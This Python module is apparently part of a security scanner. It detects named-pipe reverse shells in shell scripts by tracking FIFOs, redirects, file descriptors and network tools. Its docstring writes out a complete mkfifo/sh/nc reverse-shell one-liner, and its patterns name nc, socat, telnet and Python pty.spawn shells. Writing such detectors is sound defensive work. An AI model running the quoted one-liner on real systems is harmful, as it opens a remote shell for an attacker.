"""CLAWSECCHECK-B-1048 / B-1142: the named-pipe reverse shell, found by STRUCTURE.

`mkfifo f; cat f | sh -i 2>&1 | nc HOST PORT > f` is convicted when ONE pipeline holds

* a shell stage (bare interactive shell, a `sh -c` read-eval loop, or an interpreter that
  `pty.spawn`s / `exec`s a shell),
* a network stage (nc / ncat / socat / telnet / `openssl s_client` / `curl telnet://`),
* and a FIFO this file created that one stage READS and another stage WRITES.

Reads and writes are collected from redirects (`<f`, `>f`, `<>f`), fd duplications of an
fd opened on the FIFO (`exec 3<>f; ... <&3 ... >&3`), `cat f`, `tee f` and `dd if=/of=`.
Paths are compared after `cd` tracking and `normpath`; a trailing `|` / `||` / `&&` joins
the next line. Leaf module: stdlib only, no verdict, no import of the check layers. The
caller feeds it one comment-stripped logical line at a time and supplies the quote mask.
"""
from __future__ import annotations

import posixpath
import re

SHELLS = frozenset({"sh", "bash", "dash", "zsh", "ash", "ksh"})
NETS = frozenset({"nc", "ncat", "netcat", "nc.openbsd", "nc.traditional", "socat", "telnet"})
# wrappers that run the next word as a command -> flags that take a SEPARATE value
_WRAP_VALUE_FLAGS = {
    "sudo": ("-u", "-g", "-h", "-p", "-C", "-D", "-R", "-T"),
    "command": (), "exec": (), "nohup": (), "env": ("-u", "-C", "-S"), "builtin": (),
    "busybox": (), "setsid": (), "unbuffer": (),
    "stdbuf": ("-i", "-o", "-e"),
    "nice": ("-n",),
    "ionice": ("-c", "-n", "-p", "-P", "-u"),
    "taskset": ("-c",),  # `taskset MASK cmd`: one positional mask unless -c LIST
    "chrt": (),  # `chrt -f PRIO cmd`: one positional priority
}
_KEYWORDS = frozenset({"do", "then", "else", "elif", "{", "!", "time"})
_ASSIGN_RE = re.compile(r"(?:^|[\s;&|(])([A-Za-z_]\w*)=([^\s;&|()]+)")
_DUP_RE = re.compile(r"^(\d*)([<>])&(\d+)$")
_RW_RE = re.compile(r"^(\d*)<>(.*)$")
_REDIR_RE = re.compile(r"^(\d*)(>>?|<)(?!&)(.*)$")
_FD_OPEN_RE = re.compile(r"^(\d+)(<>|>>?|<)(?!&)(.*)$")
_PY_RE = re.compile(r"^(?:python[\d.]*|perl|ruby)$")
_PY_SHELL_RE = re.compile(
    r"(?:pty\.spawn|os\.exec\w+)\(\s*[\[(]?\s*[\"'](?:\S*/)?(?:ba|da|z|k|a)?sh[\"']"
)
# Same pattern as skillast._SH_REV_SOCAT_NET_RE (duplicated: leaf module, no import cycle):
# socat is a network stage only with a tcp/udp/ssl/sctp address, never UNIX-CONNECT/FILE.
_SOCAT_NET_RE = re.compile(r"(?<![\w-])(?:tcp|udp|ssl|openssl|sctp)[\w-]*:", re.I)
_NC_UNIX_RE = re.compile(r"^-[A-Za-z]*U")  # nc/ncat -U (also clustered, -Uv / -lU): unix socket
_READ_EVAL_RE = re.compile(r"\bread\b.*(?:\beval\b|\|\s*(?:ba|da|z|k|a)?sh\b)", re.S)


def pipelines(line: str, mask) -> list:
    """`[[stage words]]` per pipeline of one logical line (unquoted `;` `&&` `||` `&` `(` `)`
    backtick end a pipeline, an unquoted `|` / `|&` ends a stage; quotes are stripped)."""
    pipes, stages, cur = [], [], []
    n = len(line)

    def word_end():
        if cur:
            stages[-1].append("".join(cur).strip("'\""))
            cur.clear()

    def stage_end():
        word_end()
        stages.append([])

    def pipe_end():
        stage_end()
        pipes.append([w for w in stages if w])
        stages.clear()
        stages.append([])

    stages.append([])
    i = 0
    while i < n:
        c = line[i]
        two = line[i : i + 2]
        if mask[i]:
            cur.append(c)
        elif c.isspace():
            word_end()
        elif two == "||" or two == "&&":
            pipe_end()
            i += 1
        elif two == "|&":
            stage_end()
            i += 1
        elif c == "|":
            stage_end()
        elif c == "&" and not (i and line[i - 1] in "<>") and line[i + 1 : i + 2] not in (">", "&"):
            pipe_end()
        elif c in ";()`":
            pipe_end()
        else:
            cur.append(c)
        i += 1
    pipe_end()
    return [p for p in pipes if p]


def cmd_index(words: list) -> int:
    """Index of the command word of one stage: past loop/branch keywords, wrappers (with
    their flags, flag values and positional mask/priority) and `VAR=val` prefixes."""
    i, n = 0, len(words)
    while i < n:
        w = words[i]
        base = w.rsplit("/", 1)[-1]
        if w in _KEYWORDS:
            i += 1
        elif base == "timeout":
            i += 1
            while i < n and words[i].startswith("-"):
                i += 1
            i += 1  # the duration
        elif base in _WRAP_VALUE_FLAGS:
            vals, had = _WRAP_VALUE_FLAGS[base], False
            i += 1
            while i < n and words[i].startswith("-") and len(words[i]) > 1:
                flag = words[i]
                i += 1
                if flag in vals:
                    had = True
                    i += 1
            if base == "chrt" or (base == "taskset" and not had):
                i += 1
        elif "=" in w.split("/")[0] and not w.startswith("-"):
            i += 1
        else:
            break
    return min(i, n)


def _norm(path: str, cwd: str) -> str:
    path = path.strip("'\"")
    if not path or path.startswith("&"):
        return path
    if not path.startswith("/") and cwd:
        path = posixpath.join(cwd, path)
    return posixpath.normpath(path)


def _stage(words: list, cwd: str, fds: dict) -> tuple:
    """`(kind, reads, writes)`: kind shell|net|other."""
    k = cmd_index(words)
    if k >= len(words):
        return "other", [], []
    name = words[k].rsplit("/", 1)[-1]
    reads, writes, args, j = [], [], [], k + 1
    while j < len(words):
        w = words[j]
        dup, rw, m = _DUP_RE.match(w), _RW_RE.match(w), _REDIR_RE.match(w)
        if dup:
            path = fds.get(dup.group(3))
            if path and dup.group(2) == "<" and dup.group(1) in ("", "0"):
                reads.append(path)
            elif path and dup.group(2) == ">":
                writes.append(path)
        elif rw:
            tgt = rw.group(2) or (words[j + 1] if j + 1 < len(words) else "")
            j += 0 if rw.group(2) else 1
            reads.append(_norm(tgt, cwd))
            writes.append(_norm(tgt, cwd))
        elif m:
            tgt = m.group(3) or (words[j + 1] if j + 1 < len(words) else "")
            j += 0 if m.group(3) else 1
            if m.group(2) == "<":
                if m.group(1) in ("", "0"):
                    reads.append(_norm(tgt, cwd))
            else:
                writes.append(_norm(tgt, cwd))
        else:
            args.append(w)
        j += 1
    if name in SHELLS:
        # a BARE interactive shell (flags only), or a `-c` script that reads stdin lines
        # and evals/pipes them; `sh deploy.sh` / `sh -c 'filter'` is an ordinary filter
        flags = [a for a in args if a.startswith("-")]
        if all(a.startswith("-") and not (a[1:2] != "-" and "c" in a) for a in args):
            return "shell", reads, writes
        if any(a[1:2] != "-" and "c" in a for a in flags):
            script = [a for a in args if not a.startswith("-")]
            if script and _READ_EVAL_RE.search(script[0]):
                return "shell", reads, writes
        return "other", reads, writes
    if _PY_RE.match(name) and any(_PY_SHELL_RE.search(a) for a in args):
        return "shell", reads, writes
    if name == "socat":
        if any(_SOCAT_NET_RE.search(a) for a in args):
            return "net", reads, writes
    elif name in NETS and args and not any(_NC_UNIX_RE.match(a) for a in args):
        return "net", reads, writes
    elif name == "openssl" and "s_client" in args:
        return "net", reads, writes
    if name == "curl" and any(a.lower().startswith("telnet://") for a in args):
        return "net", reads, writes
    if name == "cat":
        reads += [_norm(a, cwd) for a in args if not a.startswith("-")]
    elif name == "tee":
        writes += [_norm(a, cwd) for a in args if not a.startswith("-")]
    elif name == "dd":
        reads += [_norm(a[3:], cwd) for a in args if a.startswith("if=")]
        writes += [_norm(a[3:], cwd) for a in args if a.startswith("of=")]
    return "other", reads, writes


class FifoState:
    """Per-file state: FIFOs made, fds opened on a path, the `cd` directory, a pending
    trailing-`|` continuation. `mask_fn(text)` is the caller's quote mask."""

    def __init__(self, mask_fn):
        self.mask_fn = mask_fn
        self.fifos: set = set()
        self.fds: dict = {}
        self.cwd = ""
        self.carry = ""

    def active(self, raw: str) -> bool:
        return bool(self.fifos or self.carry or "mkfifo" in raw or "mknod" in raw)

    def feed(self, line: str) -> bool:
        """True when this logical line (joined with a pending continuation) closes the loop."""
        if self.carry:
            line, self.carry = self.carry + " " + line, ""
        mask = self.mask_fn(line)
        s = line.rstrip()
        if s and (s[-1] == "|" or s.endswith("&&")) and not mask[len(s) - 1]:
            self.carry = s
            return False
        vals = {m.group(1): m.group(2).strip("'\"") for m in _ASSIGN_RE.finditer(line)}
        if vals:
            line = re.sub(
                r"\$(?:\{(\w+)\}|(\w+))",
                lambda m: vals.get(m.group(1) or m.group(2), m.group(0)),
                line,
            )
            mask = self.mask_fn(line)
        hit = False
        for stages in pipelines(line, mask):
            head = stages[0]
            k = cmd_index(head)
            cmd = head[k].rsplit("/", 1)[-1] if k < len(head) else ""
            if head[0] == "exec" or cmd in ("exec", "cd", "pushd"):
                self._track(head, k, cmd)
            if cmd == "mkfifo":
                self.fifos.update(
                    _norm(w, self.cwd)
                    for i, w in enumerate(head[k + 1 :], k + 1)
                    if w[:1] != "-" and head[i - 1] != "-m"
                )
            elif cmd == "mknod" and head[-1] == "p" and len(head) > k + 2:
                self.fifos.add(_norm(next(w for w in head[k + 1 :] if not w.startswith("-")), self.cwd))
            if len(stages) < 2 or not self.fifos:
                continue
            info = [_stage(st, self.cwd, self.fds) for st in stages]
            kinds = {kd for kd, _, _ in info}
            if "shell" not in kinds or "net" not in kinds:
                continue
            reads = {p for _, r, _ in info for p in r}
            writes = {p for _, _, w in info for p in w}
            if reads & writes & self.fifos:
                hit = True
        return hit

    def _track(self, head: list, k: int, cmd: str) -> None:
        if cmd in ("cd", "pushd"):
            tgt = next((w for w in head[k + 1 :] if not w.startswith("-")), "")
            if tgt and "$" not in tgt and "`" not in tgt:  # unknown target: keep the old cwd
                self.cwd = _norm(tgt, self.cwd) if tgt != "-" else self.cwd
            return
        for i, w in enumerate(head):
            m = _FD_OPEN_RE.match(w)
            if m:
                tgt = m.group(3) or (head[i + 1] if i + 1 < len(head) else "")
                if tgt:
                    self.fds[m.group(1)] = _norm(tgt, self.cwd)
